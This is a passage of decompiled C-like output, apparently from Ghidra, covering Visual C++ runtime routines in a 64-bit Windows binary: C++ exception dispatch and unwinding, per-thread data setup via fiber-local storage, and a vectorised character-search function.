  local_b8.ExceptionRecord = _UNK_14001f4c8;
  local_b8.ExceptionAddress = _DAT_14001f4d0;
  local_b8._24_8_ = _UNK_14001f4d8;
  local_b8.ExceptionInformation[10]._0_4_ = _DAT_14001f530;
  local_b8.ExceptionInformation[10]._4_4_ = _UNK_14001f534;
  local_b8.ExceptionInformation[0xc]._0_4_ = _DAT_14001f540;
  local_b8.ExceptionInformation[0xc]._4_4_ = _UNK_14001f544;
  local_b8.ExceptionInformation[0xd]._0_4_ = _UNK_14001f548;
  local_b8.ExceptionInformation[0xd]._4_4_ = _UNK_14001f54c;
  local_b8.ExceptionInformation[0xe] = DAT_14001f550;
  local_b8.ExceptionInformation[0] = (ULONG_PTR)FUN_140009358;
  local_b8.ExceptionInformation[2] = param_5;
  local_b8.ExceptionInformation[3] = (ULONG_PTR)param_7;
  local_b8.ExceptionInformation[7] = (ULONG_PTR)param_11;
  local_b8.ExceptionInformation[5] = *(longlong *)(param_9 + 0x18) + param_10[1];
  local_b8.ExceptionInformation[9] = *(longlong *)(param_9 + 0x20) + param_10[1];
  local_b8.ExceptionInformation[0xb] = (ULONG_PTR)param_8;
  local_b8.ExceptionInformation[8] = 0x19930520;
  local_b8.ExceptionInformation[1] = param_4;
  local_b8.ExceptionInformation[4] = param_3;
  local_b8.ExceptionInformation[6] = param_2;
  RtlUnwindEx((PVOID)*param_1,(PVOID)*param_10,&local_b8,(PVOID)0x0,(PCONTEXT)param_10[5],
              (PUNWIND_HISTORY_TABLE)param_10[8]);
  return;
}


// Function: FUN_140006428

void FUN_140006428(longlong param_1,longlong param_2)

{
  byte bVar1;
  char cVar2;
  uint uVar3;
  int iVar4;
  undefined4 uVar5;
  ulonglong uVar6;
  byte *pbVar7;
  longlong lVar8;
  byte *pbVar9;
  
  pbVar9 = *(byte **)(param_1 + 0x10);
  *(byte **)(param_1 + 8) = pbVar9;
  pbVar7 = pbVar9 + -(longlong)(char)(&DAT_14001f4a0)[*pbVar9 & 0xf];
  *(uint *)(param_1 + 0x18) = *(uint *)(pbVar7 + -4) >> ((&DAT_14001f4b0)[*pbVar9 & 0xf] & 0x1f);
  *(byte **)(param_1 + 8) = pbVar7;
  bVar1 = (&DAT_14001f4b0)[*pbVar7 & 0xf];
  pbVar7 = pbVar7 + -(longlong)(char)(&DAT_14001f4a0)[*pbVar7 & 0xf];
  uVar3 = *(uint *)(pbVar7 + -4);
  *(byte **)(param_1 + 8) = pbVar7;
  *(uint *)(param_1 + 0x1c) = uVar3 >> (bVar1 & 0x1f);
  bVar1 = (&DAT_14001f4b0)[*pbVar7 & 0xf];
  pbVar7 = pbVar7 + -(longlong)(char)(&DAT_14001f4a0)[*pbVar7 & 0xf];
  uVar3 = *(uint *)(pbVar7 + -4);
  pbVar9 = pbVar7 + 4;
  *(byte **)(param_1 + 8) = pbVar7;
  iVar4 = *(int *)(param_2 + 8);
  *(uint *)(param_1 + 0x20) = uVar3 >> (bVar1 & 0x1f);
  uVar5 = *(undefined4 *)pbVar7;
  *(byte **)(param_1 + 8) = pbVar9;
  *(undefined4 *)(param_1 + 0x24) = uVar5;
  if (iVar4 != 0) {
    uVar6 = (ulonglong)*(uint *)(param_2 + 8);
    do {
      lVar8 = (longlong)(char)(&DAT_14001f4a0)[*pbVar9 & 0xf];
      bVar1 = (&DAT_14001f4b0)[*pbVar9 & 0xf];
      pbVar7 = pbVar9 + -lVar8;
      uVar3 = *(uint *)(pbVar7 + -4);
      *(byte **)(param_1 + 8) = pbVar7;
      *(uint *)(param_1 + 0x18) = uVar3 >> (bVar1 & 0x1f);
      cVar2 = (&DAT_14001f4a0)[*pbVar7 & 0xf];
      bVar1 = (&DAT_14001f4b0)[*pbVar7 & 0xf];
      pbVar7 = pbVar9 + (-lVar8 - (longlong)cVar2);
      uVar3 = *(uint *)(pbVar7 + -4);
      *(byte **)(param_1 + 8) = pbVar7;
      *(uint *)(param_1 + 0x1c) = uVar3 >> (bVar1 & 0x1f);
      bVar1 = (&DAT_14001f4b0)[*pbVar7 & 0xf];
      pbVar9 = pbVar9 + ((-(longlong)cVar2 - (longlong)(char)(&DAT_14001f4a0)[*pbVar7 & 0xf]) -
                        lVar8);
      uVar3 = *(uint *)(pbVar9 + -4);
      *(byte **)(param_1 + 8) = pbVar9;
      *(uint *)(param_1 + 0x20) = uVar3 >> (bVar1 & 0x1f);
      uVar5 = *(undefined4 *)pbVar9;
      pbVar9 = pbVar9 + 4;
      *(byte **)(param_1 + 8) = pbVar9;
      *(undefined4 *)(param_1 + 0x24) = uVar5;
      lVar8 = (longlong)(char)(&DAT_14001f4a0)[*pbVar9 & 0xf];
      bVar1 = (&DAT_14001f4b0)[*pbVar9 & 0xf];
      pbVar7 = pbVar9 + -lVar8;
      uVar3 = *(uint *)(pbVar7 + -4);
      *(byte **)(param_1 + 8) = pbVar7;
      *(uint *)(param_1 + 0x18) = uVar3 >> (bVar1 & 0x1f);
      cVar2 = (&DAT_14001f4a0)[*pbVar7 & 0xf];
      bVar1 = (&DAT_14001f4b0)[*pbVar7 & 0xf];
      pbVar7 = pbVar9 + (-lVar8 - (longlong)cVar2);
      uVar3 = *(uint *)(pbVar7 + -4);
      *(byte **)(param_1 + 8) = pbVar7;
      *(uint *)(param_1 + 0x1c) = uVar3 >> (bVar1 & 0x1f);
      bVar1 = (&DAT_14001f4b0)[*pbVar7 & 0xf];
      pbVar9 = pbVar9 + ((-(longlong)cVar2 - (longlong)(char)(&DAT_14001f4a0)[*pbVar7 & 0xf]) -
                        lVar8);
      uVar3 = *(uint *)(pbVar9 + -4);
      *(byte **)(param_1 + 8) = pbVar9;
      *(uint *)(param_1 + 0x20) = uVar3 >> (bVar1 & 0x1f);
      uVar5 = *(undefined4 *)pbVar9;
      pbVar9 = pbVar9 + 4;
      *(byte **)(param_1 + 8) = pbVar9;
      *(undefined4 *)(param_1 + 0x24) = uVar5;
      uVar6 = uVar6 - 1;
    } while (uVar6 != 0);
  }
  return;
}


// Function: _CreateFrameInfo

/* Library Function - Single Match
    _CreateFrameInfo
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

undefined8 * _CreateFrameInfo(undefined8 *param_1,undefined8 param_2)

{
  longlong lVar1;
  undefined8 uVar2;
  
  *param_1 = param_2;
  lVar1 = FUN_140006d7c();
  if (param_1 < *(undefined8 **)(lVar1 + 0x58)) {
    lVar1 = FUN_140006d7c();
    uVar2 = *(undefined8 *)(lVar1 + 0x58);
  }
  else {
    uVar2 = 0;
  }
  param_1[1] = uVar2;
  lVar1 = FUN_140006d7c();
  *(undefined8 **)(lVar1 + 0x58) = param_1;
  return param_1;
}


// Function: FUN_140006650

void FUN_140006650(longlong param_1)

{
  longlong lVar1;
  longlong lVar2;
  bool bVar3;
  
  lVar2 = FUN_140006d7c();
  if (param_1 == *(longlong *)(lVar2 + 0x58)) {
    lVar2 = FUN_140006d7c();
    lVar2 = *(longlong *)(lVar2 + 0x58);
    while (lVar2 != 0) {
      lVar1 = *(longlong *)(lVar2 + 8);
      bVar3 = param_1 == lVar2;
      lVar2 = lVar1;
      if (bVar3) {
        lVar2 = FUN_140006d7c();
        *(longlong *)(lVar2 + 0x58) = lVar1;
        return;
      }
    }
  }
                    /* WARNING: Subroutine does not return */
  FUN_14000ea48();
}


// Function: FUN_1400066a4

undefined8 FUN_1400066a4(void)

{
  longlong lVar1;
  
  lVar1 = FUN_140006d7c();
  return *(undefined8 *)(lVar1 + 0x60);
}


// Function: FUN_1400066b8

undefined8 FUN_1400066b8(void)

{
  longlong lVar1;
  
  lVar1 = FUN_140006d7c();
  return *(undefined8 *)(lVar1 + 0x68);
}


// Function: FUN_1400066cc

void FUN_1400066cc(undefined8 param_1)

{
  longlong lVar1;
  
  lVar1 = FUN_140006d7c();
  *(undefined8 *)(lVar1 + 0x60) = param_1;
  return;
}


// Function: FUN_1400066e4

void FUN_1400066e4(undefined8 param_1)

{
  longlong lVar1;
  
  lVar1 = FUN_140006d7c();
  *(undefined8 *)(lVar1 + 0x68) = param_1;
  return;
}


// Function: __CxxFrameHandler3

/* Library Function - Single Match
    __CxxFrameHandler3
   
   Library: Visual Studio 2019 Release */

void __CxxFrameHandler3(int *param_1,__uint64 param_2,ULONG_PTR param_3,
                       _xDISPATCHER_CONTEXT *param_4)

{
  undefined8 uVar1;
  longlong lVar2;
  __uint64 local_res8;
  
  uVar1 = *(undefined8 *)(param_4 + 8);
  local_res8 = param_2;
  lVar2 = FUN_140006d7c();
  *(undefined8 *)(lVar2 + 0x60) = uVar1;
  uVar1 = *(undefined8 *)(param_1 + 0xe);
  lVar2 = FUN_140006d7c();
  *(undefined8 *)(lVar2 + 0x68) = uVar1;
  lVar2 = FUN_140006d7c();
  thunk_FUN_1400089ec(param_1,&local_res8,param_3,param_4,
                      (_s_FuncInfo *)
                      ((ulonglong)**(uint **)(param_4 + 0x38) + *(longlong *)(lVar2 + 0x60)),0,0,0);
  return;
}


// Function: FUN_140006784

void FUN_140006784(int *param_1,__uint64 param_2,ULONG_PTR param_3,_xDISPATCHER_CONTEXT *param_4)

{
  undefined8 uVar1;
  longlong lVar2;
  __uint64 local_res8;
  FuncInfo4 local_28 [4];
  undefined8 local_24;
  undefined8 local_1c;
  undefined4 local_14;
  
  uVar1 = *(undefined8 *)(param_4 + 8);
  local_28[0] = (FuncInfo4)0x0;
  local_24 = 0;
  local_1c = 0;
  local_14 = 0;
  local_res8 = param_2;
  lVar2 = FUN_140006d7c();
  *(undefined8 *)(lVar2 + 0x60) = uVar1;
  uVar1 = *(undefined8 *)(param_1 + 0xe);
  lVar2 = FUN_140006d7c();
  *(undefined8 *)(lVar2 + 0x68) = uVar1;
  lVar2 = FUN_140006d7c();
  FUN_140005c48((byte *)((ulonglong)**(uint **)(param_4 + 0x38) + *(longlong *)(lVar2 + 0x60)),
                (byte *)local_28,*(longlong *)(param_4 + 8),**(int **)(param_4 + 0x10),'\0');
  FUN_140008ecc(param_1,&local_res8,param_3,param_4,local_28,0,0,0);
  return;
}


// Function: FUN_14000684c

undefined8 FUN_14000684c(PEXCEPTION_RECORD param_1,PVOID param_2,longlong param_3,longlong *param_4)

{
  uint uVar1;
  longlong lVar2;
  uint *puVar3;
  int iVar4;
  ulonglong uVar5;
  uint uVar6;
  ulonglong uVar7;
  uint uVar8;
  ulonglong uVar9;
  ulonglong uVar10;
  PEXCEPTION_RECORD local_38;
  longlong local_30;
  
  __except_validate_context_record(param_3);
  lVar2 = param_4[1];
  puVar3 = (uint *)param_4[7];
  uVar10 = *param_4 - lVar2;
  uVar8 = *(uint *)(param_4 + 9);
  local_38 = param_1;
  local_30 = param_3;
  if ((param_1->ExceptionFlags & 0x66) == 0) {
    for (; uVar8 < *puVar3; uVar8 = uVar8 + 1) {
      uVar5 = (ulonglong)uVar8;
      if (((puVar3[uVar5 * 4 + 1] <= uVar10) && (uVar10 < puVar3[uVar5 * 4 + 2])) &&
         (puVar3[uVar5 * 4 + 4] != 0)) {
        if (puVar3[uVar5 * 4 + 3] != 1) {
          iVar4 = (*(code *)((ulonglong)puVar3[uVar5 * 4 + 3] + lVar2))(&local_38,param_2);
          if (iVar4 < 0) {
            return 0;
          }
          if (iVar4 < 1) goto LAB_140006973;
        }
        if (((param_1->ExceptionCode == 0xe06d7363) && (PTR_FUN_14001f5f8 != (undefined *)0x0)) &&
           (uVar5 = FUN_14001d240(0x14001f5f8), (int)uVar5 != 0)) {
          (*(code *)PTR_FUN_14001f5f8)(param_1,1);
        }
        FUN_14000a110();
        RtlUnwindEx(param_2,(PVOID)((ulonglong)puVar3[((ulonglong)uVar8 + 1) * 4] + lVar2),param_1,
                    (PVOID)(ulonglong)param_1->ExceptionCode,(PCONTEXT)param_4[5],
                    (PUNWIND_HISTORY_TABLE)param_4[8]);
        FUN_14000a140();
      }
LAB_140006973:
    }
  }
  else {
    uVar5 = param_4[4] - lVar2;
    for (; uVar1 = *puVar3, uVar8 < uVar1; uVar8 = uVar8 + 1) {
      uVar9 = (ulonglong)uVar8;
      if ((puVar3[uVar9 * 4 + 1] <= uVar10) && (uVar10 < puVar3[uVar9 * 4 + 2])) {
        if ((param_1->ExceptionFlags & 0x20) != 0) {
          uVar7 = 0;
          if (uVar1 != 0) {
            do {
              if ((((puVar3[uVar7 * 4 + 1] <= uVar5) && (uVar5 < puVar3[uVar7 * 4 + 2])) &&
                  (puVar3[uVar7 * 4 + 4] == puVar3[uVar9 * 4 + 4])) &&
                 (puVar3[uVar7 * 4 + 3] == puVar3[uVar9 * 4 + 3])) break;
              uVar6 = (int)uVar7 + 1;
              uVar7 = (ulonglong)uVar6;
            } while (uVar6 < uVar1);
          }
          if ((uint)uVar7 != *puVar3) {
            return 1;
          }
        }
        if (puVar3[((ulonglong)uVar8 + 1) * 4] == 0) {
          *(uint *)(param_4 + 9) = uVar8 + 1;
          (*(code *)((ulonglong)puVar3[(ulonglong)uVar8 * 4 + 3] + lVar2))
                    (CONCAT71((int7)((ulonglong)uVar8 * 2 >> 8),1));
        }
        else if ((uVar5 == puVar3[((ulonglong)uVar8 + 1) * 4]) &&
                ((param_1->ExceptionFlags & 0x20) != 0)) {
          return 1;
        }
      }
    }
  }
  return 1;
}


// Function: FUN_140006a64

void FUN_140006a64(int *param_1)

{
  byte *pbVar1;
  
  if (((((param_1 != (int *)0x0) && (*param_1 == -0x1f928c9d)) && (param_1[6] == 4)) &&
      ((param_1[8] == 0x19930520 || (param_1[8] + 0xe66cfadfU < 2)))) &&
     (pbVar1 = *(byte **)(param_1 + 0xc), pbVar1 != (byte *)0x0)) {
    if (*(int *)(pbVar1 + 4) == 0) {
      if (((*pbVar1 & 0x10) != 0) && (**(longlong **)(param_1 + 10) != 0)) {
        (*(code *)PTR__guard_dispatch_icall_14001f390)();
      }
    }
    else {
      FUN_140006ad8(*(undefined8 *)(param_1 + 10),
                    (undefined *)((longlong)*(int *)(pbVar1 + 4) + *(longlong *)(param_1 + 0xe)));
    }
  }
  return;
}


// Function: FUN_140006ad8

void FUN_140006ad8(undefined8 param_1,undefined *UNRECOVERED_JUMPTABLE)

{
                    /* WARNING: Could not recover jumptable at 0x000140006ad8. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  (*(code *)UNRECOVERED_JUMPTABLE)();
  return;
}


// Function: _IsExceptionObjectToBeDestroyed

/* Library Function - Single Match
    _IsExceptionObjectToBeDestroyed
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

undefined4 _IsExceptionObjectToBeDestroyed(longlong param_1)

{
  longlong lVar1;
  longlong *plVar2;
  
  lVar1 = FUN_140006d7c();
  plVar2 = *(longlong **)(lVar1 + 0x58);
  while( true ) {
    if (plVar2 == (longlong *)0x0) {
      return 1;
    }
    if (*plVar2 == param_1) break;
    plVar2 = (longlong *)plVar2[1];
  }
  return 0;
}


// Function: __AdjustPointer

/* Library Function - Single Match
    __AdjustPointer
   
   Library: Visual Studio */

longlong __AdjustPointer(longlong param_1,int *param_2)

{
  longlong lVar1;
  
  lVar1 = *param_2 + param_1;
  if (-1 < param_2[1]) {
    lVar1 = lVar1 + (longlong)*(int *)((longlong)param_2[2] + *(longlong *)(param_2[1] + param_1)) +
                    (longlong)param_2[1];
  }
  return lVar1;
}


// Function: FUN_140006b30

undefined8 FUN_140006b30(undefined8 *param_1)

{
  int *piVar1;
  undefined8 uVar2;
  longlong lVar3;
  
  piVar1 = (int *)*param_1;
  if ((*piVar1 == -0x1fbcbcae) || (*piVar1 == -0x1fbcb0b3)) {
    lVar3 = FUN_140006d7c();
    if (0 < *(int *)(lVar3 + 0x30)) {
      lVar3 = FUN_140006d7c();
      *(int *)(lVar3 + 0x30) = *(int *)(lVar3 + 0x30) + -1;
    }
  }
  else if (*piVar1 == -0x1f928c9d) {
    lVar3 = FUN_140006d7c();
    *(int **)(lVar3 + 0x20) = piVar1;
    uVar2 = param_1[1];
    lVar3 = FUN_140006d7c();
    *(undefined8 *)(lVar3 + 0x28) = uVar2;
                    /* WARNING: Subroutine does not return */
    FUN_14000ea20();
  }
  return 0;
}


// Function: FUN_140006b98

longlong FUN_140006b98(void)

{
  longlong lVar1;
  
  lVar1 = FUN_140006d7c();
  return lVar1 + 0x20;
}


// Function: FUN_140006bac

longlong FUN_140006bac(void)

{
  longlong lVar1;
  
  lVar1 = FUN_140006d7c();
  return lVar1 + 0x28;
}


// Function: Unwind@140006bc0

void Unwind_140006bc0(void)

{
                    /* WARNING: Subroutine does not return */
  FUN_14000ea20();
}


// Function: FUN_140006bcc

char * FUN_140006bcc(ulonglong param_1,char param_2)

{
  uint uVar1;
  ushort uVar2;
  uint uVar3;
  char *pcVar4;
  char *pcVar5;
  undefined1 auVar6 [16];
  undefined1 in_XMM1 [16];
  undefined1 auVar7 [16];
  undefined1 auVar8 [16];
  undefined1 auVar9 [16];
  char cVar10;
  char cVar11;
  char cVar12;
  char cVar13;
  
  pcVar4 = (char *)(param_1 & 0xfffffffffffffff0);
  auVar7 = pshuflw(in_XMM1,ZEXT216(CONCAT11(param_2,param_2)),0);
  auVar9[0] = -(*pcVar4 == '\0');
  auVar9[1] = -(pcVar4[1] == '\0');
  auVar9[2] = -(pcVar4[2] == '\0');
  auVar9[3] = -(pcVar4[3] == '\0');
  auVar9[4] = -(pcVar4[4] == '\0');
  auVar9[5] = -(pcVar4[5] == '\0');
  auVar9[6] = -(pcVar4[6] == '\0');
  auVar9[7] = -(pcVar4[7] == '\0');
  auVar9[8] = -(pcVar4[8] == '\0');
  auVar9[9] = -(pcVar4[9] == '\0');
  auVar9[10] = -(pcVar4[10] == '\0');
  auVar9[0xb] = -(pcVar4[0xb] == '\0');
  auVar9[0xc] = -(pcVar4[0xc] == '\0');
  auVar9[0xd] = -(pcVar4[0xd] == '\0');
  auVar9[0xe] = -(pcVar4[0xe] == '\0');
  auVar9[0xf] = -(pcVar4[0xf] == '\0');
  cVar10 = auVar7[0];
  auVar6[0] = -(*pcVar4 == cVar10);
  cVar11 = auVar7[1];
  auVar6[1] = -(pcVar4[1] == cVar11);
  cVar12 = auVar7[2];
  auVar6[2] = -(pcVar4[2] == cVar12);
  cVar13 = auVar7[3];
  auVar6[3] = -(pcVar4[3] == cVar13);
  auVar6[4] = -(pcVar4[4] == cVar10);
  auVar6[5] = -(pcVar4[5] == cVar11);
  auVar6[6] = -(pcVar4[6] == cVar12);
  auVar6[7] = -(pcVar4[7] == cVar13);
  auVar6[8] = -(pcVar4[8] == cVar10);
  auVar6[9] = -(pcVar4[9] == cVar11);
  auVar6[10] = -(pcVar4[10] == cVar12);
  auVar6[0xb] = -(pcVar4[0xb] == cVar13);
  auVar6[0xc] = -(pcVar4[0xc] == cVar10);
  auVar6[0xd] = -(pcVar4[0xd] == cVar11);
  auVar6[0xe] = -(pcVar4[0xe] == cVar12);
  auVar6[0xf] = -(pcVar4[0xf] == cVar13);
  auVar6 = auVar6 | auVar9;
  uVar3 = (uint)(ushort)((ushort)(SUB161(auVar6 >> 7,0) & 1) |
                         (ushort)(SUB161(auVar6 >> 0xf,0) & 1) << 1 |
                         (ushort)(SUB161(auVar6 >> 0x17,0) & 1) << 2 |
                         (ushort)(SUB161(auVar6 >> 0x1f,0) & 1) << 3 |
                         (ushort)(SUB161(auVar6 >> 0x27,0) & 1) << 4 |
                         (ushort)(SUB161(auVar6 >> 0x2f,0) & 1) << 5 |
                         (ushort)(SUB161(auVar6 >> 0x37,0) & 1) << 6 |
                         (ushort)(SUB161(auVar6 >> 0x3f,0) & 1) << 7 |
                         (ushort)(SUB161(auVar6 >> 0x47,0) & 1) << 8 |
                         (ushort)(SUB161(auVar6 >> 0x4f,0) & 1) << 9 |
                         (ushort)(SUB161(auVar6 >> 0x57,0) & 1) << 10 |
                         (ushort)(SUB161(auVar6 >> 0x5f,0) & 1) << 0xb |
                         (ushort)(SUB161(auVar6 >> 0x67,0) & 1) << 0xc |
                         (ushort)(SUB161(auVar6 >> 0x6f,0) & 1) << 0xd |
                         (ushort)(SUB161(auVar6 >> 0x77,0) & 1) << 0xe |
                        (ushort)(byte)(auVar6[0xf] >> 7) << 0xf) & -1 << ((byte)param_1 & 0xf);
  pcVar5 = pcVar4;
  if (uVar3 == 0) {
    do {
      pcVar4 = pcVar5 + 0x10;
      auVar7[0] = -(*pcVar4 == '\0');
      auVar7[1] = -(pcVar5[0x11] == '\0');
      auVar7[2] = -(pcVar5[0x12] == '\0');
      auVar7[3] = -(pcVar5[0x13] == '\0');
      auVar7[4] = -(pcVar5[0x14] == '\0');
      auVar7[5] = -(pcVar5[0x15] == '\0');
      auVar7[6] = -(pcVar5[0x16] == '\0');
      auVar7[7] = -(pcVar5[0x17] == '\0');
      auVar7[8] = -(pcVar5[0x18] == '\0');
      auVar7[9] = -(pcVar5[0x19] == '\0');
      auVar7[10] = -(pcVar5[0x1a] == '\0');
      auVar7[0xb] = -(pcVar5[0x1b] == '\0');
      auVar7[0xc] = -(pcVar5[0x1c] == '\0');
      auVar7[0xd] = -(pcVar5[0x1d] == '\0');
      auVar7[0xe] = -(pcVar5[0x1e] == '\0');
      auVar7[0xf] = -(pcVar5[0x1f] == '\0');
      auVar8[0] = -(*pcVar4 == cVar10);
      auVar8[1] = -(pcVar5[0x11] == cVar11);
      auVar8[2] = -(pcVar5[0x12] == cVar12);
      auVar8[3] = -(pcVar5[0x13] == cVar13);
      auVar8[4] = -(pcVar5[0x14] == cVar10);
      auVar8[5] = -(pcVar5[0x15] == cVar11);
      auVar8[6] = -(pcVar5[0x16] == cVar12);
      auVar8[7] = -(pcVar5[0x17] == cVar13);
      auVar8[8] = -(pcVar5[0x18] == cVar10);
      auVar8[9] = -(pcVar5[0x19] == cVar11);
      auVar8[10] = -(pcVar5[0x1a] == cVar12);
      auVar8[0xb] = -(pcVar5[0x1b] == cVar13);
      auVar8[0xc] = -(pcVar5[0x1c] == cVar10);
      auVar8[0xd] = -(pcVar5[0x1d] == cVar11);
      auVar8[0xe] = -(pcVar5[0x1e] == cVar12);
      auVar8[0xf] = -(pcVar5[0x1f] == cVar13);
      auVar8 = auVar8 | auVar7;
      uVar2 = (ushort)(SUB161(auVar8 >> 7,0) & 1) | (ushort)(SUB161(auVar8 >> 0xf,0) & 1) << 1 |
              (ushort)(SUB161(auVar8 >> 0x17,0) & 1) << 2 |
              (ushort)(SUB161(auVar8 >> 0x1f,0) & 1) << 3 |
              (ushort)(SUB161(auVar8 >> 0x27,0) & 1) << 4 |
              (ushort)(SUB161(auVar8 >> 0x2f,0) & 1) << 5 |
              (ushort)(SUB161(auVar8 >> 0x37,0) & 1) << 6 |
              (ushort)(SUB161(auVar8 >> 0x3f,0) & 1) << 7 |
              (ushort)(SUB161(auVar8 >> 0x47,0) & 1) << 8 |
              (ushort)(SUB161(auVar8 >> 0x4f,0) & 1) << 9 |
              (ushort)(SUB161(auVar8 >> 0x57,0) & 1) << 10 |
              (ushort)(SUB161(auVar8 >> 0x5f,0) & 1) << 0xb |
              (ushort)(SUB161(auVar8 >> 0x67,0) & 1) << 0xc |
              (ushort)(SUB161(auVar8 >> 0x6f,0) & 1) << 0xd |
              (ushort)(SUB161(auVar8 >> 0x77,0) & 1) << 0xe |
              (ushort)(byte)(auVar8[0xf] >> 7) << 0xf;
      uVar3 = (uint)uVar2;
      pcVar5 = pcVar4;
    } while (uVar2 == 0);
  }
  uVar1 = 0;
  if (uVar3 != 0) {
    for (; (uVar3 >> uVar1 & 1) == 0; uVar1 = uVar1 + 1) {
    }
  }
  pcVar5 = (char *)0x0;
  if (pcVar4[uVar1] == param_2) {
    pcVar5 = pcVar4 + uVar1;
  }
  return pcVar5;
}


// Function: FUN_140006c4c

void FUN_140006c4c(longlong *param_1,byte *param_2)

{
  ULONG_PTR UVar1;
  PVOID local_38;
  ULONG_PTR local_30;
  longlong *local_28;
  byte *local_20;
  PVOID local_18;
  
  UVar1 = 0x19930520;
  if ((param_2 != (byte *)0x0) && ((*param_2 & 0x10) != 0)) {
    param_2 = *(byte **)(*(longlong *)(*param_1 + -8) + 0x30);
    (*(code *)PTR__guard_dispatch_icall_14001f390)();
  }
  local_38 = (PVOID)0x0;
  if (param_2 != (byte *)0x0) {
    local_38 = RtlPcToFileHeader(param_2,&local_38);
    if (((*param_2 & 8) != 0) || (local_38 == (PVOID)0x0)) {
      UVar1 = 0x1994000;
    }
  }
  local_30 = UVar1;
  local_28 = param_1;
  local_20 = param_2;
  local_18 = local_38;
  RaiseException(0xe06d7363,1,4,&local_30);
  return;
}


// Function: __vcrt_initialize

/* Library Function - Single Match
    __vcrt_initialize
   
   Library: Visual Studio 2019 Release */

ulonglong __vcrt_initialize(void)

{
  undefined4 uVar1;
  ulonglong uVar2;
  undefined4 extraout_var;
  
  uVar2 = __vcrt_initialize_locks();
  if ((char)uVar2 != '\0') {
    uVar1 = __vcrt_initialize_ptd();
    if ((char)uVar1 != '\0') {
      return CONCAT71((int7)(CONCAT44(extraout_var,uVar1) >> 8),1);
    }
    uVar2 = __vcrt_uninitialize_locks();
  }
  return uVar2 & 0xffffffffffffff00;
}


// Function: __vcrt_uninitialize

/* Library Function - Single Match
    __vcrt_uninitialize
   
   Library: Visual Studio 2019 Release */

undefined8 __vcrt_uninitialize(char param_1)

{
  undefined8 in_RAX;
  
  if (param_1 == '\0') {
    FUN_140006eac();
    in_RAX = __vcrt_uninitialize_locks();
  }
  return CONCAT71((int7)((ulonglong)in_RAX >> 8),1);
}


// Function: FUN_140006d44

int FUN_140006d44(longlong param_1,longlong param_2)

{
  int iVar1;
  
  if (param_1 == param_2) {
    return 0;
  }
  iVar1 = strcmp((char *)(param_1 + 9),(char *)(param_2 + 9));
  return iVar1;
}


// Function: FUN_140006d5c

void FUN_140006d5c(undefined *param_1)

{
  if ((param_1 != (undefined *)0x0) && (param_1 != &DAT_14004c180)) {
    thunk_FUN_14000f150(param_1);
  }
  return;
}


// Function: FUN_140006d7c

void FUN_140006d7c(void)

{
  LPVOID pvVar1;
  
  pvVar1 = FUN_140006d98();
  if (pvVar1 != (LPVOID)0x0) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  FUN_14000ea48();
}


// Function: FUN_140006d98

LPVOID FUN_140006d98(void)

{
  DWORD dwErrCode;
  int iVar1;
  LPVOID pvVar2;
  LPVOID pvVar3;
  LPVOID pvVar4;
  
  if (DAT_14004b0c0 == 0xffffffff) {
    pvVar3 = (LPVOID)0x0;
  }
  else {
    dwErrCode = GetLastError();
    pvVar2 = (LPVOID)__vcrt_FlsGetValue(DAT_14004b0c0);
    pvVar4 = (LPVOID)0x0;
    pvVar3 = pvVar4;
    if (((pvVar2 != (LPVOID)0xffffffffffffffff) && (pvVar3 = pvVar2, pvVar2 == (LPVOID)0x0)) &&
       (iVar1 = __vcrt_FlsSetValue(DAT_14004b0c0,(LPVOID)0xffffffffffffffff), pvVar3 = pvVar4,
       iVar1 != 0)) {
      pvVar3 = _calloc_base(1,0x80);
      if ((pvVar3 == (LPVOID)0x0) || (iVar1 = __vcrt_FlsSetValue(DAT_14004b0c0,pvVar3), iVar1 == 0))
      {
        __vcrt_FlsSetValue(DAT_14004b0c0,(LPVOID)0x0);
        pvVar2 = pvVar3;
      }
      else {
        *(undefined4 *)((longlong)pvVar3 + 0x78) = 0xfffffffe;
        pvVar2 = pvVar4;
        pvVar4 = pvVar3;
      }
      thunk_FUN_14000f150(pvVar2);
      pvVar3 = pvVar4;
    }
    SetLastError(dwErrCode);
  }
  return pvVar3;
}


// Function: __vcrt_initialize_ptd

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */
/* Library Function - Single Match
    __vcrt_initialize_ptd
   
   Library: Visual Studio 2019 Release */

uint __vcrt_initialize_ptd(void)

{
  uint uVar1;
  int iVar2;
  uint3 extraout_var;
  
  uVar1 = __vcrt_FlsAlloc(FUN_140006d5c);
  DAT_14004b0c0 = uVar1;
  if (uVar1 != 0xffffffff) {
    iVar2 = __vcrt_FlsSetValue(uVar1,&DAT_14004c180);
    if (iVar2 != 0) {
      _DAT_14004c1f8 = 0xfffffffe;
      return CONCAT31((int3)((uint)iVar2 >> 8),1);
    }
    FUN_140006eac();
    uVar1 = (uint)extraout_var << 8;
  }
  return uVar1 & 0xffffff00;
}


// Function: FUN_140006eac

undefined1 FUN_140006eac(void)

{
  if (DAT_14004b0c0 != -1) {
    __vcrt_FlsFree(DAT_14004b0c0);
    DAT_14004b0c0 = -1;
  }
  return 1;
}


// Function: FUN_140006ed4

void FUN_140006ed4(longlong *param_1,ulonglong *param_2,longlong param_3)

{
  if (*(int *)((longlong)*(int *)(param_3 + 0x1c) + *param_1) == -2) {
    FUN_140006f80(param_3,(longlong)param_2,*param_2);
  }
  return;
}


// Function: GetUnwindTryBlock

/* Library Function - Single Match
    public: static int __cdecl __FrameHandler3::GetUnwindTryBlock(unsigned __int64 * __ptr64,struct
   _xDISPATCHER_CONTEXT * __ptr64,struct _s_FuncInfo const * __ptr64)
   
   Libraries: Visual Studio 2017 Release, Visual Studio 2019 Release */

int __cdecl
__FrameHandler3::GetUnwindTryBlock
          (__uint64 *param_1,_xDISPATCHER_CONTEXT *param_2,_s_FuncInfo *param_3)

{
  longlong *plVar1;
  longlong local_res18 [2];
  
  plVar1 = FUN_140005e40((longlong *)param_1,(ulonglong *)param_2,(longlong)param_3,local_res18);
  return *(int *)((longlong)param_3->dispUnwindHelp + 4 + *plVar1);
}


// Function: SetState

/* Library Function - Single Match
    public: static void __cdecl __FrameHandler3::SetState(unsigned __int64 * __ptr64,struct
   _s_FuncInfo const * __ptr64,int)
   
   Libraries: Visual Studio 2017 Release, Visual Studio 2019 Release */

void __cdecl __FrameHandler3::SetState(__uint64 *param_1,_s_FuncInfo *param_2,int param_3)

{
